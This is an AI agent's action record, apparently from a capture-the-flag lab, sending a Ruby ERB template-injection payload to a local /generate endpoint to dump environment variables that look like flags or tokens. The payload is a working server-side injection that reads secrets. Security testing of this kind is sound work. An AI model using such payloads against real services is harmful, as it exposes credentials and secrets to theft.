# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"扫描所有环境变量中形如 flag 的值（长度≥8 的 token），排查 FLAG 是否藏在其他键名下","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"number":"1","sentence":"H:\u003c%= ENV.to_h.to_a.map{|k,v| (v.to_s =~ /^[?A-Za-z0-9_\\-]{8,}$/) ? \"#{k}=#{v}\" : nil}.compact.first(8).join(' ; ') %\u003e|END"},"method":"POST","timeout":20,"url":"http://127.0.0.1:4567/generate"},"identifier":"scan_flag_like_values"}
```

